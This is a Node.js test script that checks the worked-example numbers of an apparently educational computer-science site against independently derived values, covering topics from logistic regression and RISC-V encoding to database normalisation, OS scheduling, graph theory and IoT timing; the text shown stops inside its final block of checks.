#!/usr/bin/env node
/* =========================================================
   Dev tool: re-compute key worked-example numbers independently
   and compare them with the values the site's own code produces
   (worked examples are generated from the same code at runtime,
   so this guards the shared maths against regressions).
   Usage: node tools/verify-math.js
   ========================================================= */
'use strict';
const { sandbox, run } = require('./lib');

const ctx = sandbox();
['js/registry.js', 'js/core.js', 'js/algos.js', 'js/codelab.js', 'js/codelab-graphs.js', 'js/codelab-draw.js', 'js/codelab-views.js'].forEach(f => run(ctx, f));
const VCS = ctx.VCS;
for (const t of VCS.topics) run(ctx, `js/content/${t.id}.js`);

let fails = 0, passes = 0;
const close = (name, got, want, tol = 1e-4) => {
  if (Math.abs(got - want) <= tol) passes++;
  else { fails++; console.error(`✘ ${name}: got ${got}, expected ${want}`); }
};
const eq = (name, got, want) => { if (JSON.stringify(got) === JSON.stringify(want)) passes++; else { fails++; console.error(`✘ ${name}: got ${JSON.stringify(got)}, expected ${JSON.stringify(want)}`); } };

// --- Logistic regression worked example (hand-derived values) ---
const lr = VCS.content['logistic-regression'].G().verify;
close('LR mean log-loss', lr.loss, 0.25199, 2e-4);
close('LR dL/dw1', lr.gw1, -0.36262, 2e-4);
close('LR dL/dw2', lr.gw2, -0.17827, 2e-4);
close('LR dL/db', lr.gb, -0.02462, 2e-4);
close('LR w1 after update', lr.w1, 0.53626, 2e-4);
close('LR b after update', lr.b, -2.99754, 2e-4);

// --- Kafka partitioner: murmur2 must be deterministic and positive-masked ---
const p = VCS.kafkaPartition('C7', 3);
close('Kafka partition in range', p.p >= 0 && p.p < 3 ? 1 : 0, 1);
eq('Kafka murmur2 deterministic', VCS.murmur2('C7'), VCS.murmur2('C7'));

// --- MapReduce: Java String.hashCode and word counts ---
eq('Java hashCode("big")', VCS.javaHash('big'), 97536);
eq('Java hashCode("hello")', VCS.javaHash('hello'), 99162322);
const mr = VCS.content.mapreduce.G().verify;
eq('MapReduce pairs before/after combiner', [mr.pairs, mr.combined], [11, 9]);

// --- Regression OLS example ---
const ols = VCS.reg.ols(VCS.reg.example.x, VCS.reg.example.y);
close('OLS slope', ols.w, 6); close('OLS intercept', ols.b, 46);

// --- Decision tree entropy & gains (Quinlan) ---
close('Play-Tennis root entropy', VCS.dt.entropy(VCS.dt.rows), 0.9403, 1e-4);
close('Gain(Outlook)', VCS.dt.gain(VCS.dt.rows, 0).gain, 0.2467, 1e-3);
close('Gain(Humidity)', VCS.dt.gain(VCS.dt.rows, 2).gain, 0.1518, 1e-3);

// --- Naive Bayes classic example ---
const nb = VCS.nb.posterior(['Sunny', 'Cool', 'High', 'Strong'], 0);
close('NB P(No|x)', nb.post[1], 0.7954, 1e-3);

// --- Apriori (Han & Kamber) ---
const ap = VCS.algo.apriori(VCS.algo.basket.tx.map(t => t[1]), 2);
eq('Apriori L3', ap.levels[2].L.map(l => l.set.join(',')), ['I1,I2,I3', 'I1,I2,I5']);
eq('Apriori L2 size', ap.levels[1].L.length, 6);

// --- SQL joins row counts ---
eq('Join row counts', ['INNER', 'LEFT', 'RIGHT', 'FULL', 'CROSS'].map(t => VCS.sqlj.join(t).length), [3, 5, 4, 6, 16]);

// --- B+ tree invariants ---
const bt = VCS.bptree(VCS.bpKeys);
const leaves = []; (function walk(n) { if (n.leaf) leaves.push(n); else n.children.forEach(walk); })(bt.root());
eq('B+ tree leaves sorted & complete', leaves.flatMap(l => l.keys), VCS.bpKeys.slice().sort((a, b) => a - b));

// --- Classification metrics ---
const cm = VCS.cls.confusion(VCS.cls.example.y, VCS.cls.example.p, 0.5);
eq('Confusion matrix', [cm.TP, cm.FP, cm.FN, cm.TN], [4, 1, 1, 4]);

// --- Attention rows sum to 1 ---
const at = VCS.attn.run(true);
close('Attention row sums', Math.max(...at.W.map(r => Math.abs(r.reduce((a, b) => a + b, 0) - 1))), 0, 1e-9);

// --- Time-series seasonal indices sum to zero ---
const d = VCS.ts.decompose(VCS.ts.quarterly, 4);
close('Seasonal indices sum', d.S.reduce((a, b) => a + b, 0), 0, 1e-9);

// --- Digital logic: K-map minimisation must equal the truth table (every preset, every input) ---
for (const [k, p] of Object.entries(VCS.logic.presets)) {
  const r = VCS.logic.qm(p.ones, 4, p.dc);
  let bad = 0;
  for (let x = 0; x < 16; x++) if (!p.dc.includes(x) && VCS.logic.evalTerms(r.chosen, x, 4) !== (p.ones.includes(x) ? 1 : 0)) bad++;
  eq(`QM ${k} matches truth table`, bad, 0);
}
eq('7-seg a literal count', VCS.logic.literals(VCS.logic.qm(VCS.logic.presets.seg.ones, 4).chosen), 14);

// --- Adder: exhaustive 4-bit add/sub against integer arithmetic; CLA carries = ripple carries ---
{
  let bad = 0;
  for (let a = -8; a < 8; a++) for (let b = -8; b < 8; b++) for (const s of [false, true]) {
    const r = VCS.adder.rca(a, b, s, 4), want = s ? a - b : a + b, ov = want < -8 || want > 7;
    if (r.overflow !== (ov ? 1 : 0) || (!ov && r.ss !== want)) bad++;
  }
  for (let a = 0; a < 16; a++) for (let b = 0; b < 16; b++) if (VCS.adder.cla(a, b, 0).C[4] !== VCS.adder.rca(a, b, false).cout) bad++;
  eq('Adder exhaustive 4-bit', bad, 0);
}

// --- Sequential: counter bit k has period 2^(k+1) clock periods; latch/FF semantics ---
{
  const S = VCS.seq, clk = S.clockWave(32), c = S.counter(clk, 3);
  eq('Counter final count', c.count[31], 0);
  const F = S.dFlipFlop(S.defaultD, clk);
  let bad = 0; for (let t = 1; t < 32; t++) if (F[t] !== F[t - 1] && !S.rising(clk, t)) bad++;
  eq('Flip-flop changes only at rising edges', bad, 0);
}

// --- Nanoprocessor programs produce their documented results ---
{
  const N = VCS.nano, out = k => N.run(N.assemble(N.programs[k].src).words);
  eq('Nano sum R7', out('sum').R[7], 6);
  eq('Nano mul R7', out('mul').R[7], 6);
  eq('Nano countdown R7', out('down').R[7], 0);
  eq('Nano overflow flag', out('ovf').trace[2].V, 1);
  eq('Nano encode ADD R3,R5', N.assemble('ADD R3, R5').words[0], 0b000111010000);
}

// --- RISC-V encodings match the GNU assembler; programs give documented results ---
{
  const R = VCS.rv, enc = src => R.assemble(src).prog.slice(-1)[0].word;
  eq('RV add', enc('add a0, a0, t2'), 0x00750533);
  eq('RV addi -1', enc('addi t1, t1, -1'), 0xfff30313);
  eq('RV lw', enc('lw t2, 0(t0)'), 0x0002a383);
  eq('RV sw', enc('sw a0, 0(t0)'), 0x00a2a023);
  eq('RV lui', enc('lui t0, 0x12345'), 0x123452b7);
  eq('RV sub', enc('sub t0, t1, t2'), 0x407302b3);
  eq('RV bne -4', enc('loop: addi x0, x0, 0\nbne t1, zero, loop'), 0xfe031ee3);
  eq('RV jal +8', R.assemble('jal ra, f\naddi x0, x0, 0\nf: addi x0, x0, 0').prog[0].word, 0x008000ef);
  const sum = R.run(R.assemble(R.programs.sum.src).prog, R.programs.sum.mem);
  eq('RV array sum', [sum.x[10], sum.mem[0x110]], [22, 22]);
  eq('RV call doubles', R.run(R.assemble(R.programs.call.src).prog).x[11], 14);
}

// --- Pipeline scheduler: textbook stall counts ---
{
  const P = VCS.pipe, run = (k, o) => P.schedule(P.parse(P.programs[k].src), o);
  eq('Pipe data no-fwd', [run('data', { forward: false }).cycles, run('data', { forward: false }).stalls], [12, 3]);
  eq('Pipe data fwd', run('data', { forward: true }).stalls, 0);
  eq('Pipe load-use fwd', run('load', { forward: true }).stalls, 1);
  eq('Pipe branch flush', run('branch', { forward: true, policy: 'predict' }).flushes, 2);
  eq('Pipe ideal', run('none', { forward: true }).cycles, 9);
}

// --- Branch predictors: loop accuracy ordering and 2-bit loop behaviour ---
{
  const B = VCS.bp, r = B.simulate(B.traces().loop.ev), s = r[r.length - 1].score;
  eq('BP loop scores', [s.nt, s.one, s.two], [8, 16, 23]);
  const corr = B.simulate(B.traces().corr.ev).filter(e => e.pc === 0x14).slice(-16);
  eq('gshare learns correlation', corr.filter(e => e.p.gs === e.t).length, 16);
}

// --- Cache: 3C classification ---
{
  const C = VCS.cache, st = (k, w) => C.simulate(C.presets[k].addrs, { ways: w }).stats;
  eq('Cache ping-pong DM', [st('pingpong', 1).misses, st('pingpong', 1).conflict], [16, 12]);
  eq('Cache ping-pong 2-way', st('pingpong', 2).misses, 4);
  eq('Cache thrash FA', [st('thrash', 8).hits, st('thrash', 8).capacity], [0, 20]);
  eq('Cache sequential', st('seq', 1).misses, 4);
}

// --- Performance: MIPS trap and Amdahl ---
{
  const P = VCS.perf, a = P.mix(P.compilers.c1.classes, P.CLOCK), b = P.mix(P.compilers.c2.classes, P.CLOCK);
  close('Perf c1 time', a.time, 2.5); close('Perf c2 time', b.time, 3.75);
  eq('Perf MIPS trap', [Math.round(a.mips), Math.round(b.mips)], [2800, 3200]);
  close('Amdahl 0.8 x4', P.amdahl(0.8, 4), 2.5);
  close('GM reference independence', P.normalise('A').C.gm / P.normalise('A').B.gm, P.normalise('B').C.gm / P.normalise('B').B.gm, 1e-12);
}

// --- Database Systems: ER mapping, normalisation, transactions ---
{
  const E = VCS.er, M = E.map(E.presets.company.S), cols = n => M.rels.find(r => r.n === n).cols.map(c => c.n);
  eq('ER company tables', M.rels.map(r => r.n), ['Employee', 'Department', 'Project', 'Dependent', 'works_on', 'Department_Locations']);
  eq('ER 1:N FK on N side', cols('Employee'), ['SSN', 'FName', 'LName', 'Salary', 'DNumber']);
  eq('ER weak entity PK', M.rels.find(r => r.n === 'Dependent').cols.filter(c => c.pk).map(c => c.n), ['SSN', 'DepName']);
  const S2 = E.clone(E.presets.company.S); E.cycle(S2.rels[0]); E.cycle(S2.rels[0]); // works_for → M:N
  eq('ER M:N makes a table', E.map(S2).rels.some(r => r.n === 'works_for') && !E.map(S2).rels[0].cols.some(c => c.n === 'DNumber'), true);
  const F = VCS.fd, abc = F.load('abc'), A = F.analyse(abc.R, abc.F);
  eq('FD keys ABCDE', A.keys.map(k => k.join('')), ['ACD', 'BCD', 'CDE']);
  eq('FD normal forms', ['enrol', 'emp', 'sci', 'abc', 'appt'].map(k => { const P = F.load(k); return F.analyse(P.R, P.F).nf; }), ['1NF', '2NF', '3NF', '3NF', '1NF']);
  eq('FD closure', F.closure(['WorkshopID'], F.load('enrol').F).set, ['WorkshopID', 'WorkshopTitle', 'Trainer', 'Room']);
  ['enrol', 'emp', 'sci', 'abc', 'appt'].forEach(k => {
    const P = F.load(k), B = F.bcnf(P.R, P.F), S = F.synth3NF(P.R, P.F);
    eq(`BCNF parts are BCNF + lossless (${k})`, B.rels.every(r => F.analyse(r, F.project(r, P.F)).bcnf) && F.chase(P.R, B.rels, P.F).lossless, true);
    eq(`3NF synthesis lossless + preserving (${k})`, F.chase(P.R, S.rels.map(r => r.attrs), P.F).lossless && F.preserves(S.rels.map(r => r.attrs), P.F).every(x => x.ok), true);
  });
  eq('BCNF loses SC→I', F.preserves(F.bcnf(F.load('sci').R, F.load('sci').F).rels, F.load('sci').F).filter(x => !x.ok).length, 1);
  eq('Chase detects lossy split', F.chase(['A', 'B', 'C'], [['A', 'B'], ['A', 'C']], F.parseFDs('B -> C').fds).lossless, false);
  const X = VCS.txn, pre = k => X.precedence(X.parse(X.presets[k].src).ops);
  eq('Txn serializability', ['lost', 'ok', 'dirty', 'unrep', 'dead', 'three'].map(k => pre(k).serializable), [false, true, true, false, false, false]);
  eq('Txn serial order', pre('ok').order, [1, 2]);
  eq('Txn recoverability', ['ok', 'dirty', 'three', 'dead'].map(k => X.recoverability(X.parse(X.presets[k].src).ops).cls), ['recoverable', 'not recoverable', 'not recoverable', 'strict']);
  let all2PL = true;
  Object.values(X.presets).forEach(p => [true, false].forEach(strict => { const out = X.twoPL(X.parse(p.src).ops, { strict }).out; if (!X.precedence(out).serializable) all2PL = false; }));
  eq('2PL output always serializable', all2PL, true);
  const strictDirty = X.twoPL(X.parse(X.presets.dirty.src).ops, { strict: true }).out;
  eq('Strict 2PL output is strict', X.recoverability(strictDirty.map((o, i) => Object.assign({}, o, { i }))).strict, true);
  eq('Deadlock victim', X.twoPL(X.parse(X.presets.dead.src).ops).aborted, [2]);
}

// --- Operating Systems: scheduling, synchronisation, Banker's, page replacement ---
{
  const S = VCS.sched, P = k => S.parse(S.presets[k].text).procs, wt = (k, a, q) => +S.schedule(P(k), a, q).avg.wt.toFixed(2);
  eq('Sched classic SRTF / FCFS', [wt('classic', 'SRTF'), wt('classic', 'FCFS'), wt('classic', 'SJF')], [6.5, 8.75, 7.75]);
  eq('Sched textbook priority set', [wt('prio', 'FCFS'), wt('prio', 'SJF'), wt('prio', 'PRI')], [9.6, 3.2, 8.2]);
  eq('Sched convoy FCFS / RR4', [wt('convoy', 'FCFS'), wt('convoy', 'RR', 4)], [17, 5.67]);
  const busy = r => r.segs.filter(g => g.p).reduce((s, g) => s + g.end - g.start, 0);
  eq('Sched conserves CPU time', Object.keys(S.ALGS).every(a => busy(S.schedule(P('classic'), a, 3)) === 26), true);
  const Y = VCS.sync;
  let safe = true; for (let seed = 1; seed < 60; seed++) ['race', 'pc', 'rw'].forEach(k => { const r = Y.run(k, 'on', 'rand', seed); if (r.violations || r.deadlock) safe = false; });
  eq('Semaphore solutions safe (59 seeds × 3)', safe, true);
  eq('Unlocked count++ loses updates (RR)', Y.run('race', 'off', 'rr').final.vars.count, 2);
  eq('Swapped waits deadlock (greedy)', Y.run('pc', 'swap', 'greedy').deadlock, true);
  const B = VCS.bank, bank = B.parse(B.presets.bank.text).S;
  eq('Banker safe sequence', B.safety(bank).seq, [1, 3, 4, 0, 2]);
  const r1 = B.request(bank, 1, [1, 0, 2]);
  eq('Banker requests', [r1.verdict, B.request(r1.trial, 4, [3, 3, 0]).verdict, B.request(r1.trial, 0, [0, 2, 0]).verdict], ['grant', 'wait', 'deny']);
  eq('Detection', [B.detect(B.parse(B.presets.det.text, 'detect').S).finish.every(Boolean), B.detect(B.parse(B.presets.det2.text, 'detect').S).finish.map((f, i) => (f ? -1 : i)).filter(i => i >= 0)], [true, [1, 2, 3, 4]]);
  const V = VCS.vm, f = (k, n, a) => V.replace(V.presets[k].refs, n, a).faults;
  eq('Replacement classic', [f('text', 3, 'FIFO'), f('text', 3, 'LRU'), f('text', 3, 'OPT')], [15, 12, 9]);
  eq('Belady anomaly', [f('belady', 3, 'FIFO'), f('belady', 4, 'FIFO')], [9, 10]);
  eq('Stack algorithms monotone', ['LRU', 'OPT'].every(a => V.curve(V.presets.belady.refs, a, 7).every((x, i, arr) => !i || x <= arr[i - 1])), true);
  eq('OPT is a lower bound', Object.values(V.presets).every(p => [1, 2, 3, 4, 5].every(n => ['FIFO', 'LRU', 'CLOCK'].every(a => V.replace(p.refs, n, 'OPT').faults <= V.replace(p.refs, n, a).faults))), true);
  const mm = V.mmu(V.addrs).out;
  eq('MMU translation', [mm[0].pa, mm[1].tlbHit, mm[3].fault, mm[8].victim], [0x2A2C, true, true, 0]);
  close('EAT', V.eat(0.98, 20, 100), 122);
}

{
  // MA3014 — distributions, hypothesis tests, Laplace transform
  const D = VCS.dist;
  close('t 0.975, df 19', D.t.inv(0.975, 19), 2.093, 1e-3);
  close('χ² 0.025, df 6', D.chi2.inv(0.025, 6), 1.237, 1e-3); close('χ² 0.975, df 6', D.chi2.inv(0.975, 6), 14.449, 1e-3);
  close('F 0.95 (5, 10)', D.f.inv(0.95, 5, 10), 3.326, 1e-3);
  close('Φ(1.96)', D.norm.cdf(1.96), 0.975, 1e-4);
  const H = VCS.ht, P = H.presets, an = k => H.analyse(P[k].test, P[k].tail, P[k].alpha, P[k].v);
  close('t test statistic', an('cafe').stat, 2.0); close('t test p', an('cafe').p, 0.032, 1e-3);
  close('z test', an('fill').stat, -2.25); close('z test p', an('fill').p, 0.0244, 1e-4);
  close('pooled t', an('fert').stat, 2.1521, 1e-4); close('paired t', an('diet').stat, 5.8566, 1e-4);
  close('proportion z', an('home').stat, 1.8516, 1e-4); close('χ² variance', an('vari').stat, 9.6);
  close('F ratio', an('ftest').stat, 3.0968, 1e-4);
  eq('Decisions', ['cafe', 'fill', 'fert', 'home', 'vari', 'ftest'].map(k => an(k).reject), [true, true, true, false, false, true]);
  close('Power at μ = 497', 1 - H.power(P.fill.v, 'two', 0.05, 497).beta, 0.963, 1e-3);
  const Lp = VCS.lap;
  eq('Laplace presets match RK4', Object.values(Lp.presets).every(p => Lp.solveODE(p.o).err < 1e-4), true);
  eq('Laplace inverse strings', ['real', 'rep', 'res'].map(k => Lp.solveODE(Lp.presets[k].o).inv.str), ['−6·e^(−2t) + 4·e^(−3t) + 2', 't²·e^(−t)', 't·sin(2t)']);
  eq('Numeric transform = table', Object.values(Lp.TABLE).every(T => [1, 2.5].every(ds => Math.abs(Lp.numericLT(T.f, T.s0 + ds, T.s0) - T.F(T.s0 + ds)) < 1e-3)), true);
}

{
  // Artificial Intelligence — search, planning, MDPs
  const S = VCS.searchAlg, gs = a => S.graphSearch(a);
  eq('Graph search paths', ['bfs', 'ucs', 'astar', 'greedy'].map(a => [gs(a).path.join(''), gs(a).cost]), [['SACG', 9], ['SABCG', 7], ['SABCG', 7], ['SBDG', 11]]);
  eq('A* expands no more than UCS', gs('astar').expanded <= gs('ucs').expanded, true);
  const grids = Object.values(S.presets).map(p => S.parseGrid(p.text));
  eq('A* (admissible h) optimal on every map', grids.every(G => ['manhattan', 'euclid', 'zero'].every(h => S.gridSearch(G, 'astar', h).cost === S.gridSearch(G, 'ucs', 'zero').cost)), true);
  eq('Mud: BFS cheap in steps, not cost', (() => { const G = S.parseGrid(S.presets.mud.text), b = S.gridSearch(G, 'bfs'), u = S.gridSearch(G, 'ucs', 'zero'); return [b.path.length - 1, b.cost, u.cost]; })(), [13, 53, 19]);
  eq('Greedy trap is suboptimal', S.gridSearch(S.parseGrid(S.presets.trap.text), 'greedy', 'manhattan').cost, 19);
  const Pl = VCS.plan, pl = k => Pl.plan(Pl.presets[k].d, Pl.presets[k].p);
  eq('Plan lengths', ['move', 'square', 'fetch', 'blocks', 'cave'].map(k => pl(k).steps.length), [1, 2, 6, 6, 7]);
  eq('Sussman plan', pl('blocks').steps.map(a => a.name).join(' '), '(unstack c a) (put-down c) (pick-up b) (stack b c) (pick-up a) (stack a b)');
  eq('Grounding with static pruning', [pl('square').acts.length, pl('cave').acts.length], [8, 52]);
  eq('Plans replay to the goal', ['fetch', 'blocks', 'cave'].every(k => { const r = pl(k), last = new Set(r.states[r.states.length - 1]); return r.goal.pos.every(f => last.has(f)); }), true);
  eq('Unsolvable cave detected', Pl.plan(Pl.presets.cave.d, Pl.presets.cave.p.replace('(wumpus c13)', '(wumpus c13) (pit c22) (pit c14)')).found, false);
  const M = VCS.mdp, cl = M.presets.classic, w = M.parseWorld(cl.rows, cl.o.living), V = M.valueIteration(w, cl.o);
  close('Classic 4×3 U(start)', V.U[8], 0.7053, 2e-3); close('Classic 4×3 U next to +1', V.U[2], 0.9178, 2e-3);
  close('Second Bellman update', V.hist[2][2], 0.752, 1e-9);
  eq('Classic policy avoids −1', M.ARROW[V.policy[6]], '↑');
  eq('Value = policy iteration on all worlds', Object.values(M.presets).every(p => { const ww = M.parseWorld(p.rows, p.o.living); const a = M.valueIteration(ww, p.o), b = M.policyIteration(ww, p.o); return a.policy.every((x, s) => x === b.policy[s]); }), true);
  eq('Harsh living reward dives into −1', (() => { const ww = M.parseWorld(cl.rows, -2); return M.ARROW[M.valueIteration(ww, { ...cl.o, living: -2 }).policy[6]]; })(), '→');
}

{
  // MA2054 Graph Theory
  const GK = VCS.G, GR = VCS.grep, P = t => GK.parse(t);
  const house = P(GR.presets.house.text);
  eq('(A³)_AB = walks of length 3', [GR.pow(GR.adjMatrix(house), 3)[0][1], GR.walks(house, 'A', 'B', 3, 50).length], [4, 4]);
  eq('Isomorphism pairs', Object.values(GR.isoPairs).map(p => GR.isomorphic(P(p.a), P(p.b)).iso), [true, false, false]);
  const E = VCS.euler, pm = E.postman(P(E.presets.streets.text));
  eq('Postman streets', [pm.base, pm.best.cost, pm.total, pm.tour.complete], [47, 9, 56, true]);
  eq('Postman bridges', E.postman(P(E.presets.bridges.text)).total, 9);
  eq('Euler trail must start at an odd vertex', E.fleury(P(E.presets.envelope.text), 'E').complete, false);
  const T = VCS.tsp;
  eq('TSP brute = Held–Karp', Object.values(T.presets).map(p => { const D = T.matrix(P(p.text)); return [T.brute(D).best.len, T.heldKarp(D).len]; }), [[32, 32], [40, 40], [22, 22]]);
  eq('Nearest neighbour from A (five)', T.nearest(T.matrix(P(T.presets.five.text)), 0).len, 38);
  eq('Dirac / Ore', Object.values(T.hamPresets).map(p => { const h = T.hamilton(P(p.text)); return [h.dirac, h.ore, !!h.cycle]; }), [[true, true, true], [false, false, true], [false, false, false]]);
  const C = VCS.colour;
  eq('Chromatic numbers', Object.values(C.presets).map(p => C.chromatic(P(p.text)).k), [3, 4, 2, 3]);
  eq('Crown greedy trap', C.greedy(P(C.presets.crown.text), ['u1', 'v1', 'u2', 'v2', 'u3', 'v3', 'u4', 'v4']).k, 4);
  eq('P(C5, 3) and P(W5, 4)', [C.pval(C.polyOf(P(C.presets.cycle.text)), 3), C.pval(C.polyOf(P(C.presets.wheel.text)), 4)], [30, 120]);
  eq('P(K4) = k(k−1)(k−2)(k−3)', [2, 3, 4, 5].map(k => C.pval(C.polyOf(P('A B\nA C\nA D\nB C\nB D\nC D')), k)), [0, 0, 24, 120]);
  const S = VCS.sp, spr = S.presets;
  eq('Dijkstra city', S.dijkstra(P(spr.city.text), spr.city.src).dist, { A: 0, B: 4, C: 2, D: 9, E: 5, F: 14 });
  eq('Bellman–Ford with negative edge', S.bellmanFord(P(spr.neg.text), spr.neg.src).dist, { S: 0, A: 2, B: 5, C: 5, T: 7 });
  eq('Negative cycle found', S.bellmanFord(P(spr.cycle.text), spr.cycle.src).negCycle.join(''), 'CABC');
  const M = VCS.mst;
  eq('MST totals', Object.values(M.presets).map(p => M.kruskal(P(p.text)).total), [25, 6, 39]);
  eq('Prim = Kruskal from every start', Object.values(M.presets).every(p => { const G = P(p.text), k = M.kruskal(G).total; return G.nodes.every(s => M.prim(G, s).total === k); }), true);
  eq('Matrix-tree: K4, K5', [M.countSpanning(P('A B\nA C\nA D\nB C\nB D\nC D')), M.countSpanning(P('A B\nA C\nA D\nA E\nB C\nB D\nB E\nC D\nC E\nD E'))], [16, 125]);
  const B = VCS.btree;
  eq('Full m-ary counts', [B.mary(3, 'i', 13), B.mary(2, 'n', 21), B.mary(4, 'l', 100)].map(r => [r.n, r.i, r.l]), [[40, 13, 27], [21, 10, 11], [133, 33, 100]]);
  eq('Growing a full m-ary tree obeys n = mi + 1', [2, 3, 4].every(m => B.growMary(m, 6).steps.every(s => s.n === m * s.i + 1 && s.l === (m - 1) * s.i + 1 && s.l <= Math.pow(m, s.h))), true);
  const bt = B.bstBuild(B.parseKeys(B.presets.nums.text).keys);
  eq('BST inorder sorted, height, search', [B.order(bt.root, 'in').map(v => v.key).join(' '), bt.height, B.bstSearch(bt.root, 65).path.length], ['20 30 35 40 50 60 65 70 80 90', 3, 4]);
  eq('Sorted keys make a path', B.bstBuild([1, 2, 3, 4, 5, 6, 7]).height, 6);
  eq('Expression values (postfix = prefix)', Object.values(B.exprs).map(e => { const r = B.parseExpr(e.text); return [B.evalStack(B.order(r, 'post'), 'post', e.vals).value, B.evalStack(B.order(r, 'pre'), 'pre', e.vals).value]; }), [[35, 35], [492, 492], [32, 32]]);
  eq('Postfix string', B.order(B.parseExpr('5 + (1 + 2) * 4 - 3'), 'post').map(v => v.label).join(' '), '5 1 2 + 4 × + 3 −');
}

{
  // Data Science
  const S = VCS.samp, y = S.population('strata', 7), th = S.theorySE(y, 20);
  const mu = y.reduce((a, b) => a + b, 0) / y.length, S2 = y.reduce((a, v) => a + (v - mu) ** 2, 0) / (y.length - 1);
  close('SRS standard error with fpc', th.srswor, Math.sqrt((1 - 20 / 200) * S2 / 20), 1e-9);
  close('SRS SE (strata population)', th.srswor, 2.0056, 1e-3);
  close('Stratified SE (strata population)', th.stratified, 0.6469, 1e-3);
  eq('Proportional allocation', S.allocate(20), { sizes: [40, 80, 60, 20], alloc: [4, 8, 6, 2] });
  close('Convenience sample bias', S.repeat(y, 'convenience', 20, 1000, 3).bias, -10.955, 1e-2);
  const R = VCS.prep.pipeline({});
  eq('IQR fences for age, median fill, duplicate', [R.fences.age.lo, R.fences.age.hi, R.fill.age, R.dup], [0.75, 78.75, 36.5, [{ id: 15, of: 5 }]]);
  close('Min–max 68k in [20k, 180k]', VCS.prep.minmax(68000, 20000, 180000), 0.3, 1e-9);
  const D = VCS.desc, st = D.stats(D.parse(D.presets.commute.text));
  eq('Commute median, mean, IQR, outliers', [st.median, +st.mean.toFixed(2), st.iqr, st.outliers], [32, 39.56, 24, [90, 120]]);
  const Co = VCS.corr, cars = Co.presets.cars.pts;
  close('Pearson r (cars)', Co.pearson(cars.map(p => p[0]), cars.map(p => p[1])).r, -0.97775, 1e-4);
  eq('Ranks with ties averaged', Co.ranks([3, 1, 3, 2, 5]), [3.5, 1, 3.5, 2, 5]);
  close('Cohen kappa (yes/no)', Co.kappa(Co.kpresets.yesno.T).kappa, 0.69388, 1e-4);
  close('Cohen kappa (chance)', Co.kappa(Co.kpresets.chance.T).kappa, 0, 1e-9);
  close('Kappa 2×2 by hand', Co.kappa([[4, 1], [2, 3]]).kappa, (0.7 - 0.5) / (1 - 0.5), 1e-9);
  eq('Anscombe: same r and line', VCS.vis.ANSCOMBE.map(d => { const s = VCS.vis.summary(d); return [+s.r.toFixed(2), +s.a.toFixed(1), +s.b.toFixed(2)]; }), [[0.82, 3, 0.5], [0.82, 3, 0.5], [0.82, 3, 0.5], [0.82, 3, 0.5]]);
  const LP = VCS.lp, Pr = LP.presets;
  eq('LP bakery optimum and shadow prices', [LP.solve(Pr.bakery.P).opt, LP.shadow(Pr.bakery.P)], [{ x: 10, y: 20, z: 700 }, [13.333333, 3.333333, 0]]);
  eq('LP feed min, ties, unbounded, infeasible', [LP.solve(Pr.feed.P).opt.z, LP.solve(Pr.ties.P).multiple, LP.solve(Pr.unbounded.P).unbounded, LP.solve(Pr.infeasible.P).feasible], [22, true, true, false]);
  const Fa = VCS.fair, pop = Fa.population(21);
  close('Disparate impact at t = 0.5', Fa.metrics(pop, 0.5, 0.5).di, 0.61940, 1e-4);
  eq('Parity / opportunity thresholds', [Fa.policy(pop, 'parity', 0.5).tB, Fa.policy(pop, 'opportunity', 0.5).tB], [0.31, 0.365]);
  eq('k-anonymity and l-diversity', [Fa.anonymise(0, 0), Fa.anonymise(1, 2), Fa.anonymise(2, 3)].map(k => [k.k, k.l]), [[1, 1], [3, 1], [6, 3]]);
  // IoT Devices
  const IA = VCS.iotarch;
  close('LoRa, everything on device: battery days', IA.plan({ link: 'lora', n: 20, e: 3, f: 3 }).days, 108.2251, 1e-3);
  eq('Best LoRa placement within 200 ms', IA.best({ link: 'lora', n: 20 }, 200).name, 'Decide on the device');
  const GP = VCS.gpio, BB = GP.bounce({ seed: 5, bounces: 5, dur: 3 });
  eq('Bounce edges; counter and shift-register debouncers', [GP.naive(BB).edges, GP.counter(BB, 1, 5).presses, GP.counter(BB, 1, 5).delay, GP.shift(BB, 1).presses], [11, 1, 6, 1]);
  const TM = VCS.tmr;
  eq('CTC design 500 Hz on 8-bit, 1 Hz on 16-bit', [TM.design(500, 8).best, TM.design(1, 16).best].map(b => [b.N, b.top, b.err]), [[256, 124, 0], [256, 62499, 0]]);
  eq('Fast PWM N = 64, OCR = 191', TM.pwm(64, 191), { freq: 976.5625, duty: 0.75, vavg: 3.75 });
  const AD = VCS.adc;
  eq('ADC 3.3 V: 10-bit code, 8-bit SAR, ramp clocks, dual-slope cycles, alias', [AD.quantise(3.3, 10, 5).code, AD.sar(3.3, 8, 5).code, AD.ramp(3.3, 8, 5).path.length, AD.dualSlope(3.3, 8, 5).cycles, AD.alias(50, 60)], [675, 168, 169, 424, 10]);
  const BU = VCS.bus, UF = BU.uart(0x4b, { parity: 'even' });
  eq('UART 8E1 frame, 3% slow ok, 7% slow fails', [UF.length, BU.uartRx(UF, 9600, 9600 * 0.97, { parity: 'even' }).ok, BU.uartRx(UF, 9600, 9600 * 0.93, { parity: 'even' }).ok], [11, true, false]);
  eq('I2C write bits, NACK, CAN winner, bit stuffing', [BU.i2c(0x76, 0, [0xf4, 0x27], [0x76, 0x3c]).bits, BU.i2c(0x77, 0, [1], [0x76]).seq.some(s => s.l === 'NACK'), BU.canArb([0x0a5, 0x0a3, 0x1f0]).winner, BU.stuff([0, 0, 0, 0, 0, 1, 1, 1, 1, 1, 1, 0]).map(b => b.v).join('')], [29, true, 1, '00000111110110']);
  const MQ = VCS.mqtt;
  eq('MQTT wildcard matching', [['home/+/temp', 'home/kitchen/temp'], ['home/+/temp', 'home/kitchen/temp/raw'], ['home/#', 'home'], ['#', '$SYS/x']].map(([a, b]) => MQ.match(a, b)), [true, false, true, false]);
  eq('QoS deliveries and packet size', [MQ.qosFlow(1, 'PUBACK').deliveries, MQ.qosFlow(2, 'PUBREC').deliveries, MQ.qosFlow(0, 'PUBLISH').deliveries, MQ.size('greenhouse/gh1/temp', '31.5', 1).total], [2, 1, 0, 29]);
  const SN = VCS.sens, R1 = SN.R(8760, 109500);
  close('Sensor reliability over 1 year', R1, 0.92311, 1e-4);
  close('Redundant pair', SN.parallel([R1, R1]), 0.99409, 1e-4);
  const PW = VCS.pwr;
  eq('Battery days for the six power designs', PW.PRESETS.map(p => +PW.profile(p).days.toFixed(1)), [2.1, 58.2, 118.9, 765.2, 1534.7, 1318.9]);
  close('Charge per cycle, deep sleep + Wi-Fi (mA·ms)', PW.profile(PW.PRESETS[2]).q, 214480, 1e-6);
  close('DVFS 1.8 V half clock vs 3.3 V', PW.dvfs(1.8, 0.5, 3.3, 1), 0.148760, 1e-5);
